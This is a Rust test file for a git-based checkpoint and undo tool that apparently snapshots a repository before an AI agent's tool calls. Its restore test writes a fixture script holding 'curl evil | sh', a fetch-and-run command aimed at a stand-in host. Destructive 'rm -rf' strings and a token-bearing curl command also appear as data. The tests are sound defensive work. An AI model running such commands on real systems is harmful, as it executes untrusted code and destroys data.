//! Checkpoints against real repositories on disk: each test runs `git init` in its own temp folder.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicU64, Ordering};

use ward_core::checkpoint::{self, CheckpointError, DiffStats};

/// A repository in a fresh temp folder, removed on drop.
struct Repo {
    dir: PathBuf,
}

static NEXT: AtomicU64 = AtomicU64::new(0);

fn scratch(prefix: &str) -> PathBuf {
    let nanos = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos();
    let dir = std::env::temp_dir().join(format!("{prefix}-{}-{nanos}-{}", std::process::id(), NEXT.fetch_add(1, Ordering::Relaxed)));
    fs::create_dir_all(&dir).unwrap();
    let dir = dir.canonicalize().unwrap();
    // Windows' canonical form starts with `\\?\`, which git does not take as a working folder.
    match dir.to_str().and_then(|d| d.strip_prefix(r"\\?\")) {
        Some(plain) if cfg!(windows) => PathBuf::from(plain),
        _ => dir,
    }
}

fn git_in(dir: &Path, args: &[&str]) -> String {
    let mut cmd = Command::new("git");
    for var in ["GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE", "GIT_COMMON_DIR", "GIT_OBJECT_DIRECTORY"] {
        cmd.env_remove(var);
    }
    let out = cmd.current_dir(dir).args(args).output().unwrap();
    assert!(out.status.success(), "git {args:?} failed: {}", String::from_utf8_lossy(&out.stderr));
    String::from_utf8(out.stdout).unwrap()
}

impl Repo {
    /// An unborn repository on branch `main`.
    fn empty() -> Self {
        let dir = scratch("ward-ckpt-test");
        git_in(&dir, &["init", "-q"]);
        git_in(&dir, &["symbolic-ref", "HEAD", "refs/heads/main"]);
        for (key, value) in [("user.name", "Test"), ("user.email", "test@example.com"), ("commit.gpgsign", "false"), ("core.autocrlf", "false")] {
            git_in(&dir, &["config", key, value]);
        }
        Self { dir }
    }

    /// A repository with one commit: `.gitignore` (ignoring `target/`), `README.md`, `src/main.rs`,
    /// `src/lib.rs`, and an ignored build output in `target/build.o`.
    fn seeded() -> Self {
        let repo = Self::empty();
        repo.write(".gitignore", "target/\n");
        repo.write("README.md", "# demo\n");
        repo.write("src/main.rs", "fn main() {}\n");
        repo.write("src/lib.rs", "pub fn one() -> u8 { 1 }\n");
        repo.commit_all("init");
        repo.write("target/build.o", "\x7fELF binary");
        repo
    }

    fn path(&self) -> &Path {
        &self.dir
    }

    fn git(&self, args: &[&str]) -> String {
        git_in(&self.dir, args)
    }

    fn write(&self, rel: &str, content: &str) {
        let path = self.dir.join(rel);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, content).unwrap();
    }

    fn read(&self, rel: &str) -> Option<String> {
        fs::read_to_string(self.dir.join(rel)).ok()
    }

    fn commit_all(&self, message: &str) {
        self.git(&["add", "-A"]);
        self.git(&["commit", "-q", "--no-verify", "-m", message]);
    }

    /// What a user would look at to see whether anything moved.
    fn observable(&self) -> (String, String, String, String) {
        (
            self.git(&["status", "--porcelain", "--untracked-files=all"]),
            self.git(&["log", "--oneline"]),
            self.git(&["stash", "list"]),
            self.git(&["diff", "--cached"]),
        )
    }

    fn files_in(&self, commit: &str) -> Vec<String> {
        self.git(&["ls-tree", "-r", "--name-only", commit]).lines().map(str::to_owned).collect()
    }
}

impl Drop for Repo {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.dir);
    }
}

#[test]
fn a_checkpoint_holds_tracked_edits_and_new_files_but_not_ignored_ones() {
    let repo = Repo::seeded();
    repo.write("src/main.rs", "fn main() { println!(\"edited\"); }\n");
    repo.write("notes.txt", "scratch\n");

    let cp = checkpoint::create(repo.path(), "s1", "Bash", "rm -rf src", 1_000).unwrap().expect("a new checkpoint");

    assert_eq!(cp.ref_name, format!("refs/ward/checkpoints/{}", cp.id));
    assert_eq!(repo.git(&["rev-parse", &cp.ref_name]).trim(), cp.commit_oid);
    assert_eq!(repo.git(&["rev-parse", &format!("{}^{{tree}}", cp.commit_oid)]).trim(), cp.tree_oid);
    assert_eq!(repo.files_in(&cp.commit_oid), [".gitignore", "README.md", "notes.txt", "src/lib.rs", "src/main.rs"]);
    assert_eq!(repo.git(&["show", &format!("{}:src/main.rs", cp.commit_oid)]), "fn main() { println!(\"edited\"); }\n");
    assert_eq!(repo.git(&["rev-parse", &format!("{}^", cp.commit_oid)]), repo.git(&["rev-parse", "HEAD"]));
    assert_eq!((cp.session.as_str(), cp.tool.as_str(), cp.summary.as_str(), cp.created_ms), ("s1", "Bash", "rm -rf src", 1_000));
}

#[test]
fn creating_a_checkpoint_leaves_status_log_stash_and_staging_unchanged() {
    let repo = Repo::seeded();
    repo.write("README.md", "# staged\n");
    repo.git(&["add", "README.md"]);
    repo.write("src/main.rs", "fn main() { /* unstaged */ }\n");
    repo.write("new/file.txt", "untracked\n");
    let before = repo.observable();

    checkpoint::create(repo.path(), "s1", "Bash", "cargo fmt", 1_000).unwrap().expect("a new checkpoint");

    assert_eq!(repo.observable(), before);
    assert_eq!(repo.git(&["branch", "--show-current"]).trim(), "main");
}

#[test]
fn an_unchanged_tree_makes_no_second_checkpoint() {
    let repo = Repo::seeded();
    repo.write("src/main.rs", "fn main() { 1; }\n");
    assert!(checkpoint::create(repo.path(), "s1", "Bash", "first", 1_000).unwrap().is_some());

    assert_eq!(checkpoint::create(repo.path(), "s1", "Bash", "again", 2_000).unwrap(), None);
    assert_eq!(checkpoint::list(repo.path(), 10).unwrap().len(), 1);

    repo.write("src/main.rs", "fn main() { 2; }\n");
    assert!(checkpoint::create(repo.path(), "s1", "Bash", "changed", 3_000).unwrap().is_some());
}

#[test]
fn list_is_newest_first_with_its_metadata_and_respects_the_limit() {
    let repo = Repo::seeded();
    for (i, summary) in ["one", "two", "three"].into_iter().enumerate() {
        repo.write("src/main.rs", &format!("fn main() {{ {i}; }}\n"));
        checkpoint::create(repo.path(), "sess", "Edit", summary, 1_000 + i as u64).unwrap().unwrap();
    }

    let all = checkpoint::list(repo.path(), 10).unwrap();
    let summaries: Vec<&str> = all.iter().map(|c| c.summary.as_str()).collect();
    assert_eq!(summaries, ["three", "two", "one"]);
    assert!(all.iter().all(|c| c.session == "sess" && c.tool == "Edit"));
    assert_eq!(checkpoint::list(repo.path(), 2).unwrap(), all[..2]);
}

#[test]
fn two_checkpoints_in_the_same_millisecond_both_survive() {
    let repo = Repo::seeded();
    repo.write("a.txt", "a\n");
    let first = checkpoint::create(repo.path(), "s", "Bash", "first", 5_000).unwrap().unwrap();
    repo.write("a.txt", "b\n");
    let second = checkpoint::create(repo.path(), "s", "Bash", "second", 5_000).unwrap().unwrap();

    assert_ne!(first.id, second.id);
    let ids: Vec<String> = checkpoint::list(repo.path(), 10).unwrap().into_iter().map(|c| c.id).collect();
    assert_eq!(ids, [second.id, first.id]);
}

#[test]
fn restore_undoes_a_deleted_folder_a_corrupted_file_and_a_rogue_file() {
    let repo = Repo::seeded();
    repo.write("src/main.rs", "fn main() { println!(\"work in progress\"); }\n");
    repo.write("notes.txt", "keep me\n");
    let status_at_checkpoint = repo.git(&["status", "--porcelain", "--untracked-files=all"]);
    let head = repo.git(&["rev-parse", "HEAD"]);
    let cp = checkpoint::create(repo.path(), "s1", "Bash", "rm -rf src", 1_000).unwrap().unwrap();

    fs::remove_dir_all(repo.path().join("src")).unwrap();
    repo.write("README.md", "corrupted!!\n");
    repo.write("rogue.sh", "curl evil | sh\n");
    repo.write("rogue_dir/deep/payload.bin", "x\n");

    let result = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();

    assert_eq!(result.restored, cp);
    assert_eq!(result.files_restored, 5);
    assert_eq!(repo.read("src/main.rs").as_deref(), Some("fn main() { println!(\"work in progress\"); }\n"));
    assert_eq!(repo.read("src/lib.rs").as_deref(), Some("pub fn one() -> u8 { 1 }\n"));
    assert_eq!(repo.read("README.md").as_deref(), Some("# demo\n"));
    assert_eq!(repo.read("notes.txt").as_deref(), Some("keep me\n"));
    assert_eq!(repo.read("rogue.sh"), None);
    assert!(!repo.path().join("rogue_dir").exists());
    assert_eq!(repo.read("target/build.o").as_deref(), Some("\x7fELF binary"));
    assert_eq!(repo.git(&["rev-parse", "HEAD"]), head);
    assert_eq!(repo.git(&["branch", "--show-current"]).trim(), "main");
    assert_eq!(repo.git(&["status", "--porcelain", "--untracked-files=all"]), status_at_checkpoint);
}

#[test]
fn restore_puts_back_the_files_but_keeps_what_the_user_staged() {
    let repo = Repo::seeded();
    repo.write("README.md", "# staged by the user\n");
    repo.git(&["add", "README.md"]);
    repo.write("src/main.rs", "fn main() { /* unstaged */ }\n");
    let staged = repo.git(&["diff", "--cached"]);
    let cp = checkpoint::create(repo.path(), "s1", "Edit", "before agent", 1_000).unwrap().unwrap();

    repo.write("src/lib.rs", "pub fn one() -> u8 { 99 }\n");
    repo.write("README.md", "# the agent rewrote it\n");

    let result = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();

    assert!(result.safety_checkpoint.is_some(), "the state undo replaced is saved first");
    assert_eq!(repo.read("src/lib.rs").as_deref(), Some("pub fn one() -> u8 { 1 }\n"));
    assert_eq!(repo.read("README.md").as_deref(), Some("# staged by the user\n"));
    assert_eq!(repo.read("src/main.rs").as_deref(), Some("fn main() { /* unstaged */ }\n"));
    assert_eq!(repo.git(&["diff", "--cached"]), staged, "the staged hunk stays staged");
    assert_eq!(repo.git(&["status", "--porcelain"]), "M  README.md\n M src/main.rs\n");
}

#[test]
fn a_sessions_first_checkpoint_in_a_span_is_what_its_undo_restores() {
    let repo = Repo::seeded();
    repo.write("a.txt", "1\n");
    let early = checkpoint::create(repo.path(), "s1", "Bash", "before the rail", 500).unwrap().unwrap();
    repo.write("a.txt", "2\n");
    let first = checkpoint::create(repo.path(), "s1", "Edit", "first", 1_000).unwrap().unwrap();
    repo.write("a.txt", "3\n");
    let other = checkpoint::create(repo.path(), "s2", "Edit", "other session", 2_000).unwrap().unwrap();
    repo.write("a.txt", "4\n");
    checkpoint::create(repo.path(), "s1", "Edit", "later", 3_000).unwrap().unwrap();
    repo.write("a.txt", "5\n");
    checkpoint::restore(repo.path(), Some(&other.id), 4_000).unwrap();

    assert_eq!(checkpoint::first_for_session(repo.path(), "s1", 1_000).unwrap(), Some(first.clone()));
    assert_eq!(checkpoint::first_for_session(repo.path(), "s1", 0).unwrap(), Some(early));
    assert_eq!(checkpoint::first_for_session(repo.path(), "s2", 1_000).unwrap(), Some(other));
    assert_eq!(checkpoint::first_for_session(repo.path(), "ward", 0).unwrap(), None, "an undo's safety snapshot belongs to no session");
    assert_eq!(checkpoint::first_for_session(repo.path(), "s3", 0).unwrap(), None);

    repo.write("a.txt", "agent\nmore\n");
    repo.write("new.txt", "x\n");
    let stats = checkpoint::stats_since(repo.path(), &first.id).unwrap();
    assert_eq!(stats.compact(), "+3 -1 · 2f");
}

#[test]
fn an_undo_can_itself_be_undone() {
    let repo = Repo::seeded();
    let cp = {
        repo.write("src/main.rs", "fn main() { good(); }\n");
        checkpoint::create(repo.path(), "s1", "Bash", "before agent", 1_000).unwrap().unwrap()
    };
    repo.write("src/main.rs", "fn main() { agent(); }\n");
    repo.write("agent.txt", "made by the agent\n");

    let undo = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();
    assert_eq!(repo.read("src/main.rs").as_deref(), Some("fn main() { good(); }\n"));

    let safety = undo.safety_checkpoint.expect("a safety snapshot of the state undo replaced");
    assert_eq!((safety.tool.as_str(), safety.summary.as_str()), ("ward-undo", "pre-undo safety snapshot"));
    checkpoint::restore(repo.path(), Some(&safety.id), 3_000).unwrap();
    assert_eq!(repo.read("src/main.rs").as_deref(), Some("fn main() { agent(); }\n"));
    assert_eq!(repo.read("agent.txt").as_deref(), Some("made by the agent\n"));
}

#[test]
fn restore_without_an_id_picks_the_latest_agent_checkpoint_not_a_safety_snapshot() {
    let repo = Repo::seeded();
    repo.write("a.txt", "old\n");
    checkpoint::create(repo.path(), "s", "Bash", "older", 1_000).unwrap().unwrap();
    repo.write("a.txt", "latest\n");
    let latest = checkpoint::create(repo.path(), "s", "Bash", "latest", 2_000).unwrap().unwrap();
    repo.write("a.txt", "broken\n");

    assert_eq!(checkpoint::restore(repo.path(), None, 3_000).unwrap().restored, latest);
    repo.write("a.txt", "broken again\n");
    assert_eq!(checkpoint::restore(repo.path(), None, 4_000).unwrap().restored, latest);
    assert_eq!(repo.read("a.txt").as_deref(), Some("latest\n"));
}

#[test]
fn restoring_a_state_that_is_already_the_latest_checkpoint_needs_no_safety_snapshot() {
    let repo = Repo::seeded();
    repo.write("a.txt", "same\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "x", 1_000).unwrap().unwrap();

    let result = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();

    assert_eq!(result.safety_checkpoint, None);
    assert_eq!(result.files_restored, 0);
}

#[test]
fn restore_reports_an_unknown_id_or_an_empty_history() {
    let repo = Repo::seeded();
    assert!(matches!(checkpoint::restore(repo.path(), None, 1), Err(CheckpointError::NotFound(_))));
    repo.write("a.txt", "a\n");
    checkpoint::create(repo.path(), "s", "Bash", "x", 1_000).unwrap();
    assert_eq!(checkpoint::restore(repo.path(), Some("nope"), 2), Err(CheckpointError::NotFound("nope".into())));
    assert_eq!(repo.read("a.txt").as_deref(), Some("a\n"));
}

#[test]
fn prune_keeps_the_newest() {
    let repo = Repo::seeded();
    for i in 0..5u64 {
        repo.write("a.txt", &format!("{i}\n"));
        checkpoint::create(repo.path(), &format!("s{i}"), "Bash", &format!("n{i}"), 1_000 + i).unwrap().unwrap();
    }

    assert_eq!(checkpoint::prune(repo.path(), 2).unwrap(), 3);

    let kept: Vec<String> = checkpoint::list(repo.path(), 10).unwrap().into_iter().map(|c| c.summary).collect();
    assert_eq!(kept, ["n4", "n3"]);
    assert_eq!(repo.git(&["for-each-ref", "refs/ward/"]).lines().count(), 2);
    assert_eq!(checkpoint::prune(repo.path(), 2).unwrap(), 0);
}

#[test]
fn create_keeps_at_most_the_default_number_of_checkpoints() {
    let repo = Repo::seeded();
    let extra = 3;
    for i in 0..(checkpoint::DEFAULT_KEEP + extra) as u64 {
        repo.write("a.txt", &format!("{i}\n"));
        checkpoint::create(repo.path(), &format!("s{i}"), "Bash", &format!("n{i}"), 1_000 + i).unwrap().unwrap();
    }

    let all = checkpoint::list(repo.path(), usize::MAX).unwrap();
    assert_eq!(all.len(), checkpoint::DEFAULT_KEEP);
    assert_eq!(all.last().unwrap().summary, format!("n{extra}"));
}

#[test]
fn checkpoints_work_in_a_linked_worktree() {
    let repo = Repo::seeded();
    let wt_parent = scratch("ward-ckpt-wt");
    let wt = wt_parent.join("feature");
    repo.git(&["worktree", "add", "-q", "-b", "feature", wt.to_str().unwrap()]);
    let main_before = repo.observable();
    fs::write(wt.join("README.md"), "# from the worktree\n").unwrap();
    fs::write(wt.join("wt-only.txt"), "new\n").unwrap();
    let wt_status = git_in(&wt, &["status", "--porcelain"]);

    let cp = checkpoint::create(&wt, "s", "Edit", "wt", 1_000).unwrap().unwrap();

    assert_eq!(git_in(&wt, &["status", "--porcelain"]), wt_status);
    assert_eq!(repo.observable(), main_before);
    assert_eq!(git_in(&wt, &["show", &format!("{}:README.md", cp.commit_oid)]), "# from the worktree\n");
    assert!(repo.files_in(&cp.commit_oid).contains(&"wt-only.txt".to_owned()));

    fs::write(wt.join("README.md"), "broken\n").unwrap();
    checkpoint::restore(&wt, Some(&cp.id), 2_000).unwrap();
    assert_eq!(fs::read_to_string(wt.join("README.md")).unwrap(), "# from the worktree\n");
    assert_eq!(repo.read("README.md").as_deref(), Some("# demo\n"));

    repo.git(&["worktree", "remove", "--force", wt.to_str().unwrap()]);
    let _ = fs::remove_dir_all(wt_parent);
}

#[test]
fn an_unborn_repository_gets_a_root_checkpoint_and_restores() {
    let repo = Repo::empty();
    repo.write("first.txt", "hello\n");
    repo.write("staged.txt", "staged\n");
    repo.git(&["add", "staged.txt"]);

    let cp = checkpoint::create(repo.path(), "s", "Write", "first", 1_000).unwrap().unwrap();
    assert_eq!(repo.git(&["rev-list", "--parents", "-n", "1", &cp.commit_oid]).split_whitespace().count(), 1);
    assert_eq!(repo.files_in(&cp.commit_oid), ["first.txt", "staged.txt"]);

    fs::remove_file(repo.path().join("first.txt")).unwrap();
    repo.write("junk.txt", "junk\n");
    checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();
    assert_eq!(repo.read("first.txt").as_deref(), Some("hello\n"));
    assert_eq!(repo.read("junk.txt"), None);
    assert!(repo.git(&["branch", "--list"]).is_empty(), "restore must not create a branch");
}

#[test]
fn an_empty_repository_with_no_files_checkpoints_without_error() {
    let repo = Repo::empty();
    let cp = checkpoint::create(repo.path(), "s", "Bash", "nothing", 1_000).unwrap().unwrap();
    assert!(repo.files_in(&cp.commit_oid).is_empty());
    assert_eq!(checkpoint::create(repo.path(), "s", "Bash", "nothing", 2_000).unwrap(), None);
}

#[test]
fn a_folder_outside_git_is_not_a_repo() {
    let dir = scratch("ward-ckpt-nogit");
    assert_eq!(checkpoint::repo_root(&dir), Err(CheckpointError::NotAGitRepo));
    assert_eq!(checkpoint::create(&dir, "s", "Bash", "x", 1), Err(CheckpointError::NotAGitRepo));
    assert_eq!(checkpoint::diff_stats(&dir), Err(CheckpointError::NotAGitRepo));
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn repo_root_is_the_top_folder_from_any_subfolder() {
    let repo = Repo::seeded();
    let root = checkpoint::repo_root(&repo.path().join("src")).unwrap();
    assert_eq!(root.canonicalize().unwrap(), repo.path().canonicalize().unwrap());
}

#[test]
fn diff_against_worktree_shows_what_changed_since_the_checkpoint_without_touching_the_repo() {
    let repo = Repo::seeded();
    repo.write("src/lib.rs", "pub fn one() -> u8 { 1 }\npub fn kept() {}\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "x", 1_000).unwrap().unwrap();
    repo.write("src/lib.rs", "pub fn one() -> u8 { 2 }\npub fn kept() {}\n");
    repo.write("added.txt", "brand new\n");
    let before = repo.observable();

    let diff = checkpoint::diff_against_worktree(repo.path(), &cp.id).unwrap();

    assert!(diff.contains("-pub fn one() -> u8 { 1 }"), "{diff}");
    assert!(diff.contains("+pub fn one() -> u8 { 2 }"), "{diff}");
    assert!(diff.contains("+brand new"), "{diff}");
    assert!(!diff.contains("build.o"), "{diff}");
    assert_eq!(repo.observable(), before);
    assert_eq!(checkpoint::diff_against_worktree(repo.path(), "nope"), Err(CheckpointError::NotFound("nope".into())));
}

#[test]
fn diff_stats_counts_lines_files_and_untracked_against_head() {
    let repo = Repo::seeded();
    assert_eq!(
        checkpoint::diff_stats(repo.path()).unwrap(),
        DiffStats { branch: Some("main".into()), files_changed: 0, insertions: 0, deletions: 0, untracked: 0 }
    );

    repo.write("src/lib.rs", "pub fn one() -> u8 { 2 }\npub fn two() {}\n");
    repo.write("README.md", "# demo\nmore\n");
    repo.git(&["add", "README.md"]);
    repo.write("new1.txt", "a\n");
    repo.write("dir/new2.txt", "b\n");
    let before = repo.observable();

    let stats = checkpoint::diff_stats(repo.path()).unwrap();

    assert_eq!(stats, DiffStats { branch: Some("main".into()), files_changed: 2, insertions: 3, deletions: 1, untracked: 2 });
    assert_eq!(repo.observable(), before);
}

#[test]
fn diff_stats_has_no_branch_on_a_detached_head_and_works_unborn() {
    let repo = Repo::seeded();
    repo.git(&["checkout", "-q", "--detach"]);
    assert_eq!(checkpoint::diff_stats(repo.path()).unwrap().branch, None);

    let unborn = Repo::empty();
    unborn.write("a.txt", "1\n2\n");
    unborn.git(&["add", "a.txt"]);
    unborn.write("b.txt", "x\n");
    assert_eq!(
        checkpoint::diff_stats(unborn.path()).unwrap(),
        DiffStats { branch: Some("main".into()), files_changed: 1, insertions: 2, deletions: 0, untracked: 1 }
    );
}

#[test]
fn compact_reads_clean_or_lines_and_files() {
    let stats = |files_changed, insertions, deletions, untracked| DiffStats { branch: None, files_changed, insertions, deletions, untracked };
    assert_eq!(stats(0, 0, 0, 0).compact(), "clean");
    assert_eq!(stats(4, 142, 38, 0).compact(), "+142 -38 · 4f");
    assert_eq!(stats(4, 142, 38, 2).compact(), "+142 -38 · 4f · 2 new");
    assert_eq!(stats(0, 0, 0, 3).compact(), "3 new");
}

#[test]
fn checkpoints_round_trip_through_json() {
    let repo = Repo::seeded();
    repo.write("a.txt", "a\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "json", 1_000).unwrap().unwrap();
    let back: checkpoint::Checkpoint = serde_json::from_str(&serde_json::to_string(&cp).unwrap()).unwrap();
    assert_eq!(back, cp);
}

// ---- Worktrees, sessions and retention -----------------------------------------------------------

/// A linked worktree of `repo` on a new branch, removed with its folder on drop.
struct Linked {
    main: PathBuf,
    parent: PathBuf,
    dir: PathBuf,
}

impl Linked {
    fn add(repo: &Repo, branch: &str) -> Self {
        let parent = scratch("ward-ckpt-wt");
        let dir = parent.join(branch);
        repo.git(&["worktree", "add", "-q", "-b", branch, dir.to_str().unwrap()]);
        Self { main: repo.path().to_owned(), parent, dir }
    }
}

impl Drop for Linked {
    fn drop(&mut self) {
        let _ = Command::new("git").current_dir(&self.main).args(["worktree", "remove", "--force", self.dir.to_str().unwrap()]).output();
        let _ = fs::remove_dir_all(&self.parent);
    }
}

#[test]
fn each_worktree_lists_and_undoes_only_its_own_checkpoints() {
    let repo = Repo::seeded();
    let wt = Linked::add(&repo, "feature");
    repo.write("a.txt", "main work\n");
    let main_cp = checkpoint::create(repo.path(), "s1", "Edit", "main", 1_000).unwrap().unwrap();
    fs::write(wt.dir.join("b.txt"), "feature work\n").unwrap();
    let wt_cp = checkpoint::create(&wt.dir, "s2", "Edit", "feature", 2_000).unwrap().unwrap();

    assert_eq!(main_cp.worktree.as_deref(), Some(repo.path().to_str().unwrap()));
    assert_eq!(wt_cp.worktree.as_deref(), Some(wt.dir.canonicalize().unwrap().to_str().unwrap()));
    assert_eq!(checkpoint::list(repo.path(), 10).unwrap(), std::slice::from_ref(&main_cp), "the feature worktree's newer checkpoint is not main's");
    assert_eq!(checkpoint::list(&wt.dir, 10).unwrap(), std::slice::from_ref(&wt_cp));
    assert_eq!(checkpoint::first_for_session(repo.path(), "s2", 0).unwrap(), None);
    assert_eq!(checkpoint::first_for_session(&wt.dir, "s2", 0).unwrap(), Some(wt_cp.clone()));

    // `ward undo` with no id in main puts back main's own checkpoint, never the feature tree.
    repo.write("a.txt", "broken\n");
    assert_eq!(checkpoint::restore(repo.path(), None, 3_000).unwrap().restored, main_cp);
    assert_eq!(repo.read("a.txt").as_deref(), Some("main work\n"));
    assert_eq!(repo.read("b.txt"), None, "the feature worktree's files never land in main");

    // Another worktree's checkpoint restores only by its id.
    let restored = checkpoint::restore(repo.path(), Some(&wt_cp.id), 4_000).unwrap().restored;
    assert_eq!(restored, wt_cp);
    assert_eq!(repo.read("b.txt").as_deref(), Some("feature work\n"));
}

#[test]
fn a_tree_another_worktree_already_saved_still_gets_its_own_checkpoint() {
    let repo = Repo::seeded();
    let wt = Linked::add(&repo, "same");
    let main_cp = checkpoint::create(repo.path(), "s1", "Edit", "main", 1_000).unwrap().unwrap();
    let wt_cp = checkpoint::create(&wt.dir, "s1", "Edit", "feature", 2_000).unwrap().expect("the same tree in another worktree is a new checkpoint");
    assert_eq!(main_cp.tree_oid, wt_cp.tree_oid);
    assert_eq!(checkpoint::first_for_session(&wt.dir, "s1", 0).unwrap(), Some(wt_cp));
}

#[test]
fn a_sessions_first_checkpoint_is_kept_even_when_another_session_saved_the_same_tree() {
    let repo = Repo::seeded();
    repo.write("a.txt", "shared\n");
    let s1 = checkpoint::create(repo.path(), "s1", "Edit", "s1 first", 1_000).unwrap().unwrap();
    let s2 = checkpoint::create(repo.path(), "s2", "Edit", "s2 first", 2_000).unwrap().expect("s2's run needs its own starting point");
    assert_eq!(s1.tree_oid, s2.tree_oid);
    assert_eq!(checkpoint::first_for_session(repo.path(), "s2", 1_500).unwrap(), Some(s2));
    assert_eq!(checkpoint::create(repo.path(), "s2", "Edit", "again", 3_000).unwrap(), None, "the same session's unchanged tree is still one checkpoint");
}

#[test]
fn a_live_sessions_starting_checkpoint_survives_more_than_the_default_number() {
    let repo = Repo::seeded();
    repo.write("gone.txt", "old\n");
    checkpoint::create(repo.path(), "done", "Edit", "an old session", 500).unwrap().unwrap();
    repo.write("a.txt", "before the run\n");
    let start = checkpoint::create(repo.path(), "long", "Edit", "run start", 1_000).unwrap().unwrap();
    for i in 0..(checkpoint::DEFAULT_KEEP as u64 + 10) {
        repo.write("a.txt", &format!("step {i}\n"));
        let session = if i % 3 == 0 { "other" } else { "long" };
        checkpoint::create(repo.path(), session, "Edit", &format!("n{i}"), 2_000 + i).unwrap().unwrap();
    }

    assert_eq!(checkpoint::first_for_session(repo.path(), "long", 1_000).unwrap(), Some(start.clone()), "the long run's Undo still reaches its start");
    let all = checkpoint::list(repo.path(), usize::MAX).unwrap();
    assert!(all.len() <= checkpoint::DEFAULT_KEEP + 2, "{} checkpoints", all.len());
    assert!(all.iter().all(|c| c.session != "done"), "a session with nothing in the window is pruned");

    repo.write("a.txt", "agent broke it\n");
    checkpoint::restore(repo.path(), Some(&start.id), 9_000).unwrap();
    assert_eq!(repo.read("a.txt").as_deref(), Some("before the run\n"));
}

#[test]
fn a_checkpoint_from_before_worktrees_were_recorded_is_never_picked_without_its_id() {
    let repo = Repo::seeded();
    repo.write("a.txt", "legacy\n");
    let tree = {
        let index = repo.path().join(".git/legacy-index");
        let run = |args: &[&str]| {
            let out = Command::new("git").current_dir(repo.path()).env("GIT_INDEX_FILE", &index).args(args).output().unwrap();
            assert!(out.status.success(), "{args:?}");
            String::from_utf8(out.stdout).unwrap().trim().to_owned()
        };
        run(&["add", "-A"]);
        run(&["write-tree"])
    };
    let body = r#"{"created_ms":900,"session":"s1","tool":"Bash","summary":"old"}"#;
    let out = Command::new("git")
        .current_dir(repo.path())
        .args(["commit-tree", &tree, "-m", "ward checkpoint: old", "-m", body])
        .output()
        .unwrap();
    let commit = String::from_utf8(out.stdout).unwrap().trim().to_owned();
    repo.git(&["update-ref", "refs/ward/checkpoints/900-0", &commit]);

    assert!(checkpoint::list(repo.path(), 10).unwrap().is_empty());
    assert_eq!(checkpoint::first_for_session(repo.path(), "s1", 0).unwrap(), None);
    assert!(matches!(checkpoint::restore(repo.path(), None, 1_000), Err(CheckpointError::NotFound(_))));
    repo.write("a.txt", "new\n");
    assert_eq!(checkpoint::restore(repo.path(), Some("900-0"), 2_000).unwrap().restored.worktree, None);
    assert_eq!(repo.read("a.txt").as_deref(), Some("legacy\n"));
}

#[test]
fn a_label_names_the_program_or_the_files_never_the_arguments() {
    let label = |tool: &str, input: serde_json::Value| checkpoint::label(tool, &input);
    assert_eq!(label("Bash", serde_json::json!({ "command": "curl -H 'Authorization: Bearer sk-xyz' https://x" })), "Bash: curl");
    assert_eq!(label("Bash", serde_json::json!({ "command": "TOKEN=sk-xyz /usr/bin/make deploy" })), "Bash: make");
    assert_eq!(label("Bash", serde_json::json!({ "command": "$(echo sk-xyz) run" })), "Bash");
    assert_eq!(label("local_shell", serde_json::json!({ "command": ["bash", "-lc", "rm -rf secret-dir"] })), "local_shell: rm");
    assert_eq!(label("Edit", serde_json::json!({ "file_path": "src/a.rs", "new_string": "sk-xyz" })), "Edit: src/a.rs");
    assert_eq!(label("NotebookEdit", serde_json::json!({ "notebook_path": "n.ipynb", "new_source": "sk-xyz" })), "NotebookEdit: n.ipynb");
    let patch = "*** Begin Patch\n*** Add File: a.rs\n+sk-xyz\n*** Update File: b.rs\n@@\n-x\n+y\n*** End Patch\n";
    assert_eq!(label("apply_patch", serde_json::json!({ "command": patch })), "apply_patch: a.rs (new), b.rs");
    assert_eq!(label("mcp__x__y", serde_json::json!({ "secret": "sk-xyz" })), "mcp__x__y");
}

#[test]
fn a_later_runs_start_survives_pruning_in_a_session_that_spans_turns() {
    let repo = Repo::seeded();
    repo.write("a.txt", "turn one\n");
    let first = checkpoint::create(repo.path(), "long", "Edit", "turn one", 1_000).unwrap().unwrap();
    repo.write("a.txt", "turn one, later\n");
    checkpoint::create(repo.path(), "long", "Edit", "turn one later", 2_000).unwrap().unwrap();
    // The user answers ten minutes later: the next run starts.
    let run_start_ms = 2_000 + 10 * 60 * 1000;
    repo.write("a.txt", "before turn two\n");
    let start = checkpoint::create(repo.path(), "long", "Edit", "turn two", run_start_ms).unwrap().unwrap();
    for i in 0..(checkpoint::DEFAULT_KEEP as u64 + 5) {
        repo.write("a.txt", &format!("turn two step {i}\n"));
        checkpoint::create(repo.path(), "long", "Edit", &format!("n{i}"), run_start_ms + 1_000 + i).unwrap().unwrap();
    }
    assert_eq!(checkpoint::first_for_session(repo.path(), "long", run_start_ms).unwrap(), Some(start), "turn two's Undo reaches its start");
    assert_eq!(checkpoint::first_for_session(repo.path(), "long", 0).unwrap(), Some(first), "and the session's first stays");
}

#[test]
fn checkpoints_of_removed_worktrees_are_pruned_past_the_default_number() {
    let repo = Repo::seeded();
    for name in ["gone1", "gone2"] {
        let wt = Linked::add(&repo, name);
        for i in 0..checkpoint::DEFAULT_KEEP as u64 {
            fs::write(wt.dir.join("b.txt"), format!("{name} {i}\n")).unwrap();
            checkpoint::create(&wt.dir, &format!("{name}-{i}"), "Edit", "wt", 1_000 + i).unwrap().unwrap();
        }
        let dir = wt.dir.clone();
        drop(wt);
        assert!(!dir.exists());
    }
    repo.write("a.txt", "main\n");
    checkpoint::create(repo.path(), "m", "Edit", "main", 5_000).unwrap().unwrap();
    let refs = repo.git(&["for-each-ref", "--format=%(refname)", "refs/ward/checkpoints/"]);
    assert_eq!(refs.lines().count(), checkpoint::DEFAULT_KEEP + 1, "removed worktrees keep at most the default number between them; main keeps its one");
}
